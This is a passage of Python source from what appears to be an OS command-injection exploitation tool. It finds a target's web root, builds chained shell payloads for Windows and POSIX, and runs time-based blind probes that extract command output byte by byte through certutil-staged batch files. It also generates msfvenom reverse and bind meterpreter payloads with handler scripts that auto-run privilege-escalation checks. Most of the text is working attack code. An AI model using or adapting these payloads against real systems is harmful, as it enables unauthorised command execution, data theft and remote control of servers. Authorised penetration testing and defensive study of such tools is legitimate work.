  markers = ["/" + name + "/" for name in settings.GENERIC_DOC_ROOT_DIRECTORY_NAMES]
  if parsed.hostname:
    markers.append("/" + parsed.hostname + "/")
  below = url_path_below_web_root(url)

  for match in re.finditer(settings.DIRECTORY_REGEX, body or ""):
    path = match.group(0)
    # A leaked path is written the target's own way - a drive letter and backslashes on Windows.
    # Read in one spelling and handed back in the other, so what is returned is a path that the target
    # would recognise.
    native_separator = "\\" if "\\" in path else "/"
    drive = ""
    if re.match(r"\A[A-Za-z]:", path):
      drive, path = path[:2], path[2:]
    path = path.replace("\\", "/")
    for marker in markers:
      if marker in path:
        return (drive + path.split(marker)[0] + marker).replace("/", native_separator)
    # No document-root name in it and not the host's own: what the URL asked for is still on the
    # end of it, and taking that off leaves the root, the same way the script's own directory does.
    # Matched at the end rather than anywhere in it - a path merely carrying those names somewhere
    # in the middle says nothing about where the root is, and one starting with them cuts to "/".
    directory = re.sub(r"/[^/]*\Z", "", path)
    if below and directory.endswith(below) and len(directory) > len(below):
      return (drive + directory[:len(directory) - len(below)] + "/").replace("/", native_separator)

  return None

"""
Ask the target where it is serving from, rather than reading it off a list of the usual places.

Where a technique whose output comes back is already confirmed, the directory the script runs in is
one command away, and the URL says how far under the document root that script sits - so the root is
what is left of the one with the other taken off its end. An answer the target gave about itself is
worth more than a candidate, the same as a leaked path is above; this one is asked for rather than
waited for. Where the two do not line up - an alias, a rewrite, a script reached by a path it is not
stored under - nothing is returned and the candidates are walked exactly as before.
"""
def web_root_from_target_cwd(url):
  probe = settings.WEB_ROOT_PROBE
  if probe is None or not url:
    return None
  cmd = settings.WIN_CURRENT_DIRECTORY if settings.TARGET_OS == settings.OS.WINDOWS else settings.CURRENT_DIRECTORY
  # Asked in the state it was armed in: a probe armed by the time-based technique is read by timing
  # the answer, and one armed by the results-based technique is read off the page, which a timing
  # flag left standing would turn into an empty read however well the command itself ran.
  time_related = settings.TIME_RELATED_ATTACK
  try:
    settings.TIME_RELATED_ATTACK = settings.WEB_ROOT_PROBE_TIME_RELATED
    answer = probe(cmd)
  except Exception:
    return None
  finally:
    settings.TIME_RELATED_ATTACK = time_related
    # Asked once and then spent. A root worked out from here empties the candidate list, so a write
    # failing on it comes back through this - and an answer that was wrong the first time is wrong
    # again, which would leave the same root being offered for as long as it keeps failing. Spent,
    # the second pass falls through to the leaked path and the menu, as it would have without this.
    settings.WEB_ROOT_PROBE = None
  lines = [line.strip() for line in str(answer or "").splitlines() if line.strip()]
  cwd = lines[0] if lines else ""
  # A shell that could not run it answers with its own error rather than a path.
  if not re.match(r"\A([A-Za-z]:)?[\\/]", cwd):
    return None
  native_separator = "\\" if "\\" in cwd else "/"
  cwd = cwd.replace("\\", "/").rstrip("/")
  below = url_path_below_web_root(url)
  if below and not cwd.endswith(below):
    return None
  root = cwd[:len(cwd) - len(below)] if below else cwd
  if not root:
    return None
  return (root + "/").replace("/", native_separator)

"""
Provide custom server's root directory
"""
def custom_web_root(url, timesec, filename, http_request_method, url_time_response):
  if not settings.CUSTOM_WEB_ROOT:
    # Prefer an already auto-detected root over asking - but only a genuinely confirmed one (never
    # a banner guess, which belongs in the menu instead), and only its one, first turn, or a write
    # failure on it would keep "preferring" the very path that just failed instead of moving on.
    if not settings.WEB_ROOT_SETTLED_ONCE and settings.WEB_ROOT and not settings.WEB_ROOT_IS_GUESS and web_root_matches_os(settings.WEB_ROOT):
      settings.WEB_ROOT_CANDIDATES = []
    elif settings.WEB_ROOT_CANDIDATES:
      # A previous choice already built a list - a write failure moves to the next untried
      # candidate instead of asking the same question over again.
      settings.WEB_ROOT = settings.WEB_ROOT_CANDIDATES.pop(0)
      if settings.VERBOSITY_LEVEL != 0:
        info_msg = "Trying '" + settings.WEB_ROOT + "' instead."
        settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    else:
      # Asked of the target first, where a confirmed technique can carry the question: what it
      # answers about itself settles the root outright, and a leaked path only happens to be there.
      retrieved = web_root_from_target_cwd(url) or (web_root_from_leaked_path(url) if url else None)
      if retrieved:
        info_msg = "Retrieved the web server document root: '" + retrieved + "'."
        settings.print_data_to_stdout(settings.print_info_msg(info_msg))
        settings.WEB_ROOT = retrieved
        settings.WEB_ROOT_CANDIDATES = []
      else:
        # Said where the menu below is about to be put, not on every pass that walks the same
        # candidates again: it is the reason for that question, and repeating it without the
        # question reads as the root having failed to be worked out a second and a third time.
        if settings.WEB_ROOT_CHOICE is None:
          warn_msg = "Unable to automatically retrieve the web server document root."
          settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
        candidates = choose_web_root_candidates()
        settings.WEB_ROOT = candidates[0] if candidates else (settings.WINDOWS_DEFAULT_DOC_ROOTS[0] if settings.TARGET_OS == settings.OS.WINDOWS else settings.LINUX_DEFAULT_DOC_ROOTS[0])
        settings.WEB_ROOT_CANDIDATES = candidates[1:]
    settings.WEB_ROOT_SETTLED_ONCE = True
    settings.CUSTOM_WEB_ROOT = True

  if not settings.LOAD_SESSION:
    path = settings.WEB_ROOT
    setting_writable_dir(path)
  menu.options.web_root = settings.WEB_ROOT.strip()


"""
TEMP path for a Windows or Unix-like target, without touching WEB_ROOT or prompting.
"""
def default_tmp_path():
  if settings.TARGET_OS == settings.OS.WINDOWS:
    if "microsoft-iis" in settings.SERVER_BANNER.lower():
      settings.TMP_PATH = "C:\\Windows\\TEMP\\"
    else:
      settings.TMP_PATH = "%temp%\\"
  else:
    settings.TMP_PATH = "/tmp/"
  return normalize_target_dir(menu.options.tmp_path or settings.TMP_PATH)

"""
Return TEMP path for a Windows or Unix-like target.
"""
def check_tmp_path(url, timesec, filename, http_request_method, url_time_response):
  tmp_path = default_tmp_path()

  if not settings.LOAD_SESSION and settings.DEFAULT_WEB_ROOT != settings.WEB_ROOT:
    settings.WEB_ROOT = settings.DEFAULT_WEB_ROOT

  settings.CALL_TMP_BASED = False
  if menu.options.file_dest and '/tmp/' in menu.options.file_dest:
    settings.CALL_TMP_BASED = True

  if menu.options.web_root:
    settings.WEB_ROOT = menu.options.web_root
  else:
    # Provide custom server's root directory.
    custom_web_root(url, timesec, filename, http_request_method, url_time_response)

  settings.WEB_ROOT = normalize_target_dir(settings.WEB_ROOT)
  menu.options.web_root = settings.WEB_ROOT

  return tmp_path

"""
Check if file-based technique has failed,
then use the "/tmp/" directory for tempfile-based technique.
"""
def tfb_controller(no_result, url, timesec, filename, tmp_path, http_request_method, url_time_response):
  if no_result is True:
    from src.core.techniques.tempfile_based import tfb_handler
    path = tmp_path
    setting_writable_dir(path)
    # Nothing said where it hands back: the sweep that carries on announces itself as it continues,
    # and saying so twice over reads as two techniques where there is one.
    return tfb_handler.exploitation(url, timesec, filename, tmp_path, http_request_method, url_time_response)
  else:
    settings.print_data_to_stdout(settings.END_LINE.CR)

"""
Fit what has been resolved so far onto the single line the progress display keeps rewriting.
"""
def progress_display_text(chars, furthest, total):
  if furthest == 0:
    return ""
  if menu.options.no_truncate:
    return "".join(chars[:furthest])
  width = settings.PROGRESS_DISPLAY_WIDTH
  start = max(1, furthest - width + 1)
  text = "".join(chars[start - 1:furthest])
  if start > 1:
    text = ".." + text[2:]
  if furthest - start + 1 == width and furthest < total:
    text = text[:-2] + ".."
  return text

"""
Check if to use the "/tmp/" directory for tempfile-based technique.
"""
def use_temp_folder(no_result, url, timesec, filename, http_request_method, url_time_response):
  """
  Asked once for the run, not once per web root that failed.

  Another directory to try is what brings this round again, and the question it asks is about the
  temporary directory rather than about the one just tried - so the answer already given covers it,
  and asking a second time reads as a second obstacle where there is one.
  """
  if settings.TEMP_FOLDER_CHOICE is False:
    return False
  tmp_path = check_tmp_path(url, timesec, filename, http_request_method, url_time_response)
  while True:
    # Named individually only at '-v' above 0 - at default verbosity, every path already tried
    # was never named either, so the last one alone would not mean anything on its own.
    if settings.VERBOSITY_LEVEL != 0 or not settings.WEB_ROOT_CATEGORY_LABEL:
      where = "'" + settings.WEB_ROOT + "'"
    else:
      where = "any " + settings.WEB_ROOT_CATEGORY_LABEL + " directory"
    message = "Unable to write to " + where + ". "
    message += "Do you want to use '" + tmp_path + "' instead? [Y/n] "
    tmp_upload = settings.CHOICE_YES[0] if settings.TEMP_FOLDER_CHOICE else \
                 common.read_input(message, default="Y", check_batch=True)
    if tmp_upload in settings.CHOICE_YES:
      settings.TEMP_FOLDER_CHOICE = True
      settings.TEMPFILE_BASED_STATE = True
      call_tfb = tfb_controller(no_result, url, timesec, filename, tmp_path, http_request_method, url_time_response)
      if call_tfb is not False:
        return True
      else:
        if no_result is True:
          return False
        else:
          return True
    elif tmp_upload in settings.CHOICE_NO:
      settings.TEMP_FOLDER_CHOICE = False
      break
    elif tmp_upload in settings.CHOICE_QUIT:
      settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
      # Asked for from inside the handling of a failed request, a bare 're-raise' handed that
      # request's own error back up instead of quitting, which is not what was answered.
      raise SystemExit()
    else:
      common.invalid_option(tmp_upload)
      pass
  # continue

"""
Adjusts the timesec delay
"""
def min_safe_timesec():
  # Scale the floor by confirmed instability.
  if settings.UNSTABLE_REQUEST_CHOICE:
    min_safe_delay = settings.MIN_SAFE_TIMESEC_UNSTABLE + settings.UNSTABLE_REQUEST_BUMPS
  else:
    min_safe_delay = settings.MIN_SAFE_TIMESEC
  if settings.URL_TIME_RESPONSE:
    min_safe_delay = max(min_safe_delay, settings.URL_TIME_RESPONSE + settings.TIME_DELAY_STEP * 2)
  return min_safe_delay

"""
Adjusts the timesec delay
"""
def time_related_timesec():
  min_safe_delay = min_safe_timesec()
  if settings.TIME_RELATED_ATTACK and settings.TIMESEC < min_safe_delay:
    if min_safe_delay != settings.REPORTED_MIN_SAFE_TIMESEC:
      settings.REPORTED_MIN_SAFE_TIMESEC = min_safe_delay
      msg = "Adjusting '--time-sec' to minimum safe delay of " + str(min_safe_delay) + " second" + ("s" if min_safe_delay > 1 else "") + ". In case of inconsistencies, it will be auto-increased."
      # A value the user chose is not overridden quietly, whatever the verbosity.
      if settings.USER_APPLIED_TIMESEC:
        settings.print_data_to_stdout(settings.print_warning_msg(msg))
      elif settings.VERBOSITY_LEVEL != 0:
        settings.print_data_to_stdout(settings.print_debug_msg(msg))
    return min_safe_delay
  else:
    return max(settings.TIMESEC, min_safe_delay)

"""
Export the time related injection results
"""
def time_related_export_injection_results(cmd, separator, output, check_exec_time):
  if settings.VERBOSITY_LEVEL == 0:
    settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
  if output != "" and check_exec_time != 0 :
    info_msg = "Finished in " + time.strftime('%H:%M:%S', time.gmtime(check_exec_time)) + "."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  else:
    # Could be separator filtration on target host, or simply an invalid/wrong command.
    if output is not False :
      err_msg = "The '" + cmd + "' command did not return any output. This could be due to "
      err_msg += "'" + separator + "' filtration on the target host, or the command itself "
      err_msg += "being invalid."
      if not menu.options.interpreter:
        err_msg += " If you are confident it is valid, try the '--interpreter' option or another injection technique."
      else:
        err_msg += " If you are confident it is valid, try another injection technique."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    # Check for invalid provided command.
    else:
      err_msg = common.invalid_cmd_output(cmd)
      settings.print_data_to_stdout(settings.print_error_msg(err_msg))
    if menu.options.abort_on_empty:
      raise SystemExit(settings.EXIT_FAILURE)

"""
Success msg.
"""
def shell_success(option):
  info_msg = "Sending selected payload to the target."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))

"""
Error msg if the attack vector is available only for Windows targets.
"""
def windows_only_attack_vector():
    error_msg = "This attack vector is available only for Windows targets."
    settings.print_data_to_stdout(settings.print_error_msg(error_msg))

"""
The operator a Windows payload starts with, or None when the separator does not chain commands in
cmd.exe at all - ';', a newline and Ctrl-Z do not, so there is no payload to build for those.
"""
WINDOWS_SEPARATORS = ("&", "&&", "|", "||", "")

# The separator, where cmd.exe understands it, and nothing where it does not.
def windows_separator(separator):
  return separator if separator in WINDOWS_SEPARATORS else None

"""
The same for a POSIX shell.

Ctrl-Z is cmd.exe's end-of-file and here an ordinary byte: 'xxx\x1aecho foo' is one word, so
nothing follows it to run. CRLF leaves its carriage return on the end of the line before it, where
only a command that takes the byte as data survives it - 'sleep 5\r' is an invalid interval and
'>/tmp/f\r' writes a different file - so what it reaches is a subset of what a bare newline does.
"""
def unix_separator(separator):
  return None if separator in (settings.CTRL_Z, settings.END_LINE.CRLF) else separator

# The separator as the target's shell reads it, and nothing where it reads it as no separator at all.
def shell_separator(separator):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    return windows_separator(separator)
  return unix_separator(separator)

# Only those, so the attempt count reflects what the target's shell can actually chain on.
def chainable_separators(separators):
  return [separator for separator in separators if shell_separator(separator) is not None]

"""
Report whether the target's shell runs a second command after this separator at all. A name lookup
can still betray an injection point through one that does not - cmd.exe reads ';' as an argument
separator, so the payload lands as another argument of the target's own command - but nothing can
be run through it afterwards.
"""
def separator_chains(separator):
  return shell_separator(separator) is not None

"""
The operator a payload chains its own commands with, once it has started with the separator under
test. Unconditional, unlike '||' and '|', so every part runs no matter how the first one ended.
"""
WINDOWS_CHAIN = "&"

"""
What a Windows payload ends with when its last token is a filename or a quoted literal. cmd.exe has
no comment character, but 'rem' ignores whatever follows it, so anything the target's own command
line carries after the payload - a closing quote, another argument - lands there instead of inside
that token.
"""
WINDOWS_TAIL = WINDOWS_CHAIN + "rem" + settings.SINGLE_WHITESPACE

"""
The same tail, chained on whatever the payload itself started with. A payload that reaches for a
second separator is blocked wherever only its own one gets through, and the separator then reads as
not injectable.
"""
def windows_tail(chain):
  return chain + "rem" + settings.SINGLE_WHITESPACE

"""
The separators a Windows payload can only carry on as a pipe. Started with one of them, a payload
runs its stages one after another with a pipe as well, never with the '&' the other family uses -
a payload that reached for it would be blocked wherever only the pipe gets through.
"""
WINDOWS_PIPE_FAMILY = ("|", "||")

def windows_pipe_family(chain):
  return chain in WINDOWS_PIPE_FAMILY

"""
Run a stage to its end before what follows it, sequenced with nothing but a pipe.

'for /f' runs the command it reads before its own body, and runs that body once per line the
command printed - so a stage that prints nothing, as a write to a file does, would leave the body
never run at all. Piped into an 'echo', the stage always hands over exactly one line.
"""
def windows_piped_stage(stage, rest):
  return "for /f %z in ('cmd /c \"" + stage + "|echo .\"') do " + rest

"""
A batch file that runs a command line once, exactly as it would run typed at a prompt.

Its own first line reads the command from its third and hands it to 'cmd /c' - by then the
command is the value of a loop variable, which cmd.exe never parses again, so the one parse it
gets is the child's own. The second line ends the batch before cmd.exe reaches the command itself,
which a batch would otherwise run under its own rules for '%'.
"""
def windows_batch_runner(cmd):
  return ("@for /f \"usebackq skip=2 tokens=* eol=\" %%x in (\"%~f0\") do @cmd /c %%x" + settings.END_LINE.CRLF +
          "@exit /b" + settings.END_LINE.CRLF +
          cmd + settings.END_LINE.CRLF)

"""
A command run to completion on a Windows target, then what follows it, chained in the separator's own family.

Written into the batch above in hex, through 'certutil -decodehex': on a pipe's right-hand side
cmd.exe parses the line a second time, taking its carets in the first pass, spacing out a bracketed
group and dropping an unquoted '=' in the second, and a bracket in the command ends a group the
payload wrapped it in on any separator - so no single escaping of a command survives. Hex digits
mean nothing to cmd.exe, and the batch hands the command over once, unparsed. The optional output is
where the command's own output is written. A pipe-family separator nests the stages, the other
family joins them.
"""
def windows_staged_chain(chain, cmd, output, stages, last):
  var = settings.RANDOM_VAR_GENERATOR
  hex_file = "%temp%\\" + var + ".h"
  batch_file = "%temp%\\" + var + ".cmd"
  hexed = binascii.hexlify(windows_batch_runner(cmd).encode(settings.DEFAULT_CODEC)).decode()
  sequence = (["echo " + hexed + ">" + hex_file,
               "certutil -f -decodehex " + hex_file + settings.SINGLE_WHITESPACE + batch_file + " >nul",
               batch_file + (">" + output if output else "")] + list(stages))
  if not windows_pipe_family(chain):
    return chain + WINDOWS_CHAIN.join(sequence + [last]) + windows_tail(chain)
  payload = last
  for stage in reversed(sequence):
    payload = windows_piped_stage(stage, payload)
  return chain + payload + windows_tail(chain)

"""
A write that has to finish before the probe that reads it, chained in the separator's own family.
"""
def windows_write_then(chain, write, probe):
  if windows_pipe_family(chain):
    return windows_staged_chain(chain, write, None, [], probe)
  return chain + write + WINDOWS_CHAIN + probe + WINDOWS_TAIL

"""
The same, for a POSIX shell: '#' starts a comment, so an unterminated quote or a leftover argument
after the payload is read as one too, instead of swallowing the payload's own last token.
"""
UNIX_TAIL = settings.SINGLE_WHITESPACE + settings.COMMENT

"""
End a payload so that whatever the target's own command line carries after it is ignored.
"""
def shell_tail():
  return WINDOWS_TAIL if settings.TARGET_OS == settings.OS.WINDOWS else UNIX_TAIL

"""
End an out-of-band payload on the separator it chains on, not on a comment character the sink has
to pass as well - one that filters it reads every separator as not injectable. cmd.exe has none, so
'rem' stands in on that same separator. With no separator to close on, the tail is all there is.
"""
def terminate_oob_payload(payload, separator, target_os=None):
  if not separator:
    return payload + shell_tail()
  if (target_os or settings.TARGET_OS) == settings.OS.WINDOWS:
    return payload + windows_tail(separator)
  return terminate_payload(payload, separator)

"""
Hold the answer back for a number of seconds, without starting a PowerShell process.

'ping' waits about a second between echoes, so one more than the delay takes that many seconds. It
is on every Windows, including the versions that have no 'timeout' command, and it starts at once -
where a PowerShell launch costs a second or two of its own and varies from call to call, which is
noise a timing measurement cannot afford.
"""
def windows_sleep(timesec):
  return ("ping -n " + str(int(timesec) + 1) + settings.SINGLE_WHITESPACE + "127.0.0.1"
          + settings.SINGLE_WHITESPACE + ">nul")

"""
Whether the decision payload holds the answer back for one candidate length alone. The Windows one
compares the marker straight back instead of measuring its length, so every candidate is answered
the same way - and the shape of a sample of those says nothing about a false positive.
"""
def decision_is_length_based():
  # Without the substitution the payload cannot carry a length, so the control it is compared with would be the probe itself.
  return settings.TARGET_OS != settings.OS.WINDOWS and not settings.SKIP_SUBST

"""
The delay a time-related payload asks the target for, in seconds. The same on either target: the
answer is told apart from an undelayed one by a threshold that sits just above the target's own
response times, so seconds beyond that are paid on every probe of every character for nothing.
"""
def injected_delay(timesec):
  return int(timesec)

"""
Read a value off a Windows command and hold the answer back when it stands in the given relation
('EQU', 'GEQ', ...) to the expected one.
"""
def windows_probe(chain, cmd, operator, expected, timesec):
  # The tail matters more here than anywhere else: the delay is asked for by a command that ends in
  # a redirection, and a closing quote the target's own command line carries after it would be read
  # as part of the redirect's filename - which fails, so the delay never happens and the answer
  # comes back on time as if nothing had been injected.
  # Run through 'cmd /c', or the comparison is lost whenever the payload starts on a pipe: the shell
  # a pipe spawns for its right-hand side has no command extensions, and 'EQU'/'GEQ' are one - the
  # test then never runs, no delay is asked for, and the separator reads as not injectable.
  return chain + windows_probe_body(cmd, operator, expected, timesec) + windows_tail(chain)

"""
The probe itself, without the separator it starts on or the tail it ends with - for a payload that
has a stage of its own to run first.
"""
def windows_probe_body(cmd, operator, expected, timesec):
  # Quoted, so that an operator inside the command stays part of it - but left alone when the
  # command carries double quotes of its own, which cmd.exe would then pair up with the added ones.
  if "\"" not in cmd:
    cmd = "\"" + cmd + "\""
  return ("for /f \"tokens=* eol=\" %i in ('cmd /c " + cmd + "') do cmd /c if %i " + operator +
          settings.SINGLE_WHITESPACE + str(expected) + settings.SINGLE_WHITESPACE +
          windows_sleep(timesec))

"""
A command's Nth byte (0-based), as the two lowercase hex digits 'certutil -encodehex' writes it -
no PowerShell, and the byte never passes through a cmd.exe variable raw.

'set' gives an unescaped caret a second, corrupting pass of cmd.exe's own caret-escape handling -
reproduced live, consistent rather than flaky: a real caret at the read position is silently read
back as something else every time, with none of the run's own instability warnings to flag it. Hex
digits carry no such meaning to cmd.exe, so encoding the byte before it ever reaches 'set' sidesteps
the bug rather than working around it. Comparable with a plain GEQ/EQU: two fixed-width hex digits
sort the same way the bytes they stand for do - checked live against every digit/letter boundary
('39'/'61', '00'/'ff', ...), not just the one byte this exists for.

The command is run through a batch of its own and its output written to a file, whatever the
separator (windows_staged_chain()): the stages are joined with '&' for that family and nested
through 'for /f' loops for a pipe, where a nested loop runs once per line its command prints, so one
fed by a write that prints nothing never runs - which is what made nesting look as if it could not
work at all. The byte is then picked by its line's offset, so that one line alone is compared.
"""
def windows_hex_byte_probe(chain, cmd, num_of_chars, operator, expected_hex, timesec):
  var = settings.RANDOM_VAR_GENERATOR
  tmp_file = "%temp%\\" + var + ".tmp"
  hex_file = "%temp%\\" + var + ".hex"
  line, column = divmod(num_of_chars - 1, 16)
  # Written with each line's offset in front ('certutil' type 10), so that the line is picked by
  # comparing that offset: 'skip=' starts at a line but reads every one after it as well, and a
  # comparison made in the body of a loop then holds for whichever of those lines satisfies it.
  return windows_staged_chain(chain, cmd, tmp_file,
                              ["certutil -encodehex -f " + tmp_file + settings.SINGLE_WHITESPACE + hex_file + " 10 >nul"],
                              "for /f \"tokens=1," + str(column + 2) + "\" %b in (" + hex_file + ") do cmd /c if %b EQU " +
                              format(line * 16, "04x") + " if %c " + operator + settings.SINGLE_WHITESPACE + expected_hex +
                              settings.SINGLE_WHITESPACE + windows_sleep(timesec))

"""
How many bytes a Windows command's output is, held back when that is at least the given number.

The size of the file the output is written to, so the count is the one the bytes are then read
off: the length of a text the shell made of the output - lines joined, the last break dropped - is
a different number, and a read that went by it stopped short for every line break the output had.
"""
def windows_length_probe(chain, cmd, expected, timesec):
  tmp_file = "%temp%\\" + settings.RANDOM_VAR_GENERATOR + ".tmp"
  return windows_staged_chain(chain, cmd, tmp_file, [],
                              "for %f in (" + tmp_file + ") do cmd /c if %~zf GEQ " + str(expected) +
                              settings.SINGLE_WHITESPACE + windows_sleep(timesec))

"""
The Nth space-separated token of a file, held back when it stands in the given relation to the
expected one - for a file already written as one decimal number per character (what the
tempfile-based technique's own Windows 'cmd_execution()' writes there). No caret-through-'set'
hazard here to read around with 'certutil': a decimal digit carries no meaning to cmd.exe, so the
FOR variable is compared directly, in its own loop body, with no second 'for /f' or file of its
own needed - verified live under all four chaining separators ('|' and '||' bind only their own
immediate right-hand command, same as windows_hex_byte_probe(), so the wrapping comparison runs
through 'cmd /c' exactly as that one's does).
"""
def windows_token_probe(chain, file, token, operator, expected, timesec):
  return (chain +
          "for /f \"tokens=" + str(token) + "\" %a in (" + file + ") do cmd /c if %a " +
          operator + settings.SINGLE_WHITESPACE + str(expected) + settings.SINGLE_WHITESPACE +
          windows_sleep(timesec) + windows_tail(chain))

"""
The same comparison, answering by printing rather than by waiting.

cmd.exe hands no exit status back to a page that shows only what a command printed, so what says yes
is a marker on the page and what says no is its absence - read as the difference between two pages,
never for what it spells.
"""
def windows_boolean_probe(chain, cmd, operator, expected):
  return chain + windows_boolean_body(cmd, operator, expected) + windows_tail(chain)

"""
The printing probe without the separator it starts on or the tail it ends with.
"""
def windows_boolean_body(cmd, operator, expected):
  if "\"" not in cmd:
    cmd = "\"" + cmd + "\""
  return ("for /f \"tokens=* eol=\" %i in ('cmd /c " + cmd + "') do cmd /c if %i " + operator +
          settings.SINGLE_WHITESPACE + str(expected) + settings.SINGLE_WHITESPACE +
          "echo " + settings.BOOLEAN_MARKER)

"""
Report whether an interaction carries the result of the sum the payload asked the target to work
out. Without a sum to check, any interaction counts.
"""
def oob_proof_holds(interactions, expected):
  if not expected:
    return bool(interactions)
  """
  Compared without regard to case, because a name lookup is not guaranteed to arrive spelled the way
  it was sent - a resolver is free to change the case of what it forwards, which is the same reason
  the output a lookup carries is encoded in lowercase hex before it goes out.
  """
  expected = expected.lower()
  for interaction in interactions:
    # A lookup has no request line to read: what it carries is the name that was resolved, and the
    # sum rides in a label of its own in front of the token.
    if (interaction.protocol or "").lower() == "dns":
      if expected in (interaction.identifier or "").lower():
        return True
      continue
    lines = (interaction.raw_request or "").splitlines()
    # Only the request line, so that a number appearing in a header cannot stand in for the result.
    if lines and expected in lines[0].lower():
      return True
  return False

"""
Return the body of a raw HTTP request captured by an out-of-band server.
"""
def oob_request_body(raw_request):
  if not raw_request:
    return ""
  for delimiter in ("\r\n\r\n", "\n\n"):
    if delimiter in raw_request:
      return raw_request.split(delimiter, 1)[1]
  return ""

"""
Append the separator once more if a custom injection marker changed where the payload lands - the shared tail repeated across every payloads.py.
"""
def terminate_payload(payload, separator, keep_output=False):
  """
  End a payload so the target's own command line cannot run into it.

  What follows the injection point is the rest of the application's command, and a payload ending
  in a redirection hands it straight to the command as further arguments - which 'echo' accepts
  and writes, while most other commands refuse outright and give nothing back.

  Closed with the separator the payload is already chaining on, so what follows runs as a command
  of its own rather than as arguments to this one. Nothing new is introduced to be filtered: the
  payload ends with the one separator it is testing.

  What that takes differs by separator. ";", a newline and "&" end a command on their own, so the
  remainder simply becomes the next one. "&&", "||" and "|" are binary and need something on their
  right: the remainder usually provides it, but where the payload is the last thing in the value
  there is nothing to provide, and the shell is handed an unfinished line. A ":" closes those -
  it does nothing, and reads whatever follows as arguments it ignores.

  Not after a pipe. A shell is only required to wait for the last command of a pipeline, and ksh
  waits for nothing else: with ":" last, it returns while the commands before it are still
  running, so a delay is never seen and a request goes out after the answer. 'cat' reads the pipe
  to its end and so outlasts every command feeding it. Whatever follows lands on the ':' behind
  '||', which 'cat' never reaches - a 'cat' handed it as arguments would open them as files and
  stop reading the pipe at all. No space and no '-', so nothing a payload sent through a filter on
  either has to carry is added.
  """
  # Nothing to terminate: a separator this technique has no payload for is left empty, and the
  # callers read that emptiness as "not supported" - a lone separator would read as a payload.
  if not payload:
    return payload
  if settings.CUSTOM_INJECTION_MARKER:
    return payload + separator
  # A pipe hands this payload's own output to whatever comes next, and a technique that reads its
  # result out of the response needs that output to reach the response instead.
  if keep_output and separator == settings.PIPE_SEPARATOR:
    return payload
  if separator == settings.PIPE_SEPARATOR:
    return payload + separator + settings.PIPE_DRAIN
  return payload + separator + (settings.NO_OPERATION if separator in settings.BINARY_SEPARATORS else "")

# Whether the place under test is an HTTP header other than the cookie, whose value nothing URL-decodes.
def in_header_place():
  return bool(settings.USER_AGENT_INJECTION or settings.REFERER_INJECTION or settings.HOST_INJECTION or settings.CUSTOM_HEADER_INJECTION)

"""
Rewrite LF characters in a file-based payload for header-based injection modes, or CRLF-normalize for non-Windows targets - the shared "new line fixation" logic in fb_payloads.py.
"""
def fix_newlines_for_headers(payload, separator):
  if settings.USER_AGENT_INJECTION or settings.REFERER_INJECTION or settings.HOST_INJECTION or settings.CUSTOM_HEADER_INJECTION:
    replacement = separator
  elif settings.TARGET_OS != settings.OS.WINDOWS:
    replacement = settings.END_LINE.CR
  else:
    return payload
  # Only the interpreter's program is rewritten: a line break outside it is the separator itself, which a carriage return does not stand in for.
  return re.sub(r'(-c ")([^"]*)(")', lambda match: match.group(1) + match.group(2).replace(settings.END_LINE.LF, replacement) + match.group(3), payload, count=1)

"""
Generate an msfvenom payload and write its multi/handler .rc launcher, returning the payload's raw output - the shared logic behind bind_tcp.py's/reverse_tcp.py's PHP and Python meterpreter/bind shell options.
"""
def generate_msf_payload(payload, output, host_key, host_value, extra_msfvenom_args, strip_newlines):
  subprocess.Popen(
    "msfvenom -p " + str(payload) +
    " " + host_key + "=" + str(host_value) +
    " LPORT=" + str(settings.LPORT) +
    extra_msfvenom_args + " -o " + output + settings.NO_OUTPUT,
    shell=True
  ).wait()

  with open(output, "r+" if strip_newlines else "r") as content_file:
    data = ''.join(content_file.readlines())
    if strip_newlines:
      data = data.replace(settings.END_LINE.LF, settings.SINGLE_WHITESPACE)

  settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
  os.remove(output)

  with open(output, 'w+') as filewrite:
    filewrite.write(
      "use exploit/multi/handler" + settings.END_LINE.LF +
      "set payload " + payload + settings.END_LINE.LF +
      "set " + host_key.lower() + " " + str(host_value) + settings.END_LINE.LF +
      "set lport " + str(settings.LPORT) + settings.END_LINE.LF +
      priv_esc_autorun_line(payload) +
      "exploit" + settings.END_LINE.LF * 2
    )
  return data

"""
'--priv-esc': the handler line that runs Metasploit's own local-exploit-suggester post module
against a Meterpreter session the instant it opens - nothing to add for a plain (non-Meterpreter)
shell, which Metasploit tracks as a session but has no post-module compatibility with.
"""
def priv_esc_autorun_line(payload):
  if menu.options.priv_esc and "meterpreter" in payload:
    return "set AutoRunScript post/multi/recon/local_exploit_suggester" + settings.END_LINE.LF
  return ""

"""
Message regarding the MSF handler.
"""
def msf_launch_msg(output):
    info_msg = "Type \"msfconsole -r " + os.path.abspath(output) + "\" (in a new window)."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    if menu.options.priv_esc:
      info_msg = "Once a session opens, 'post/multi/recon/local_exploit_suggester' runs against it automatically ('--priv-esc')."
      settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    info_msg = "Once the loading finishes, press any key here to continue..."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    sys.stdin.readline().replace(settings.END_LINE.LF, "")
    # Remove the ouput file.
    os.remove(output)

"""
Set up the PHP working directory on the target host.
"""
def set_php_working_dir():
  while True:
    message = "Do you want to use '" + settings.WIN_PHP_DIR
    message += "' as PHP working directory on the target host? [Y/n] "
    php_dir = common.read_input(message, default="Y", check_batch=True)
    if php_dir in settings.CHOICE_YES:
      break
    elif php_dir in settings.CHOICE_NO:
      message = "Please provide a custom working directory for PHP (e.g. '" + settings.WIN_PHP_DIR + "') "
      settings.WIN_PHP_DIR = common.read_input(message, default=settings.WIN_PHP_DIR, check_batch=True)
      settings.USER_DEFINED_PHP_DIR = True
      break
    else:
      common.invalid_option(php_dir)
      pass

"""
Set up the Python working directory on the target host.
"""
def set_python_working_dir():
  while True:
    message = "Do you want to use '" + settings.WIN_PYTHON_INTERPRETER
    message += "' as default Python interpreter on the target host? [Y/n] "
    python_dir = common.read_input(message, default="Y", check_batch=True)
    if python_dir in settings.CHOICE_YES:
      break
    elif python_dir in settings.CHOICE_NO:
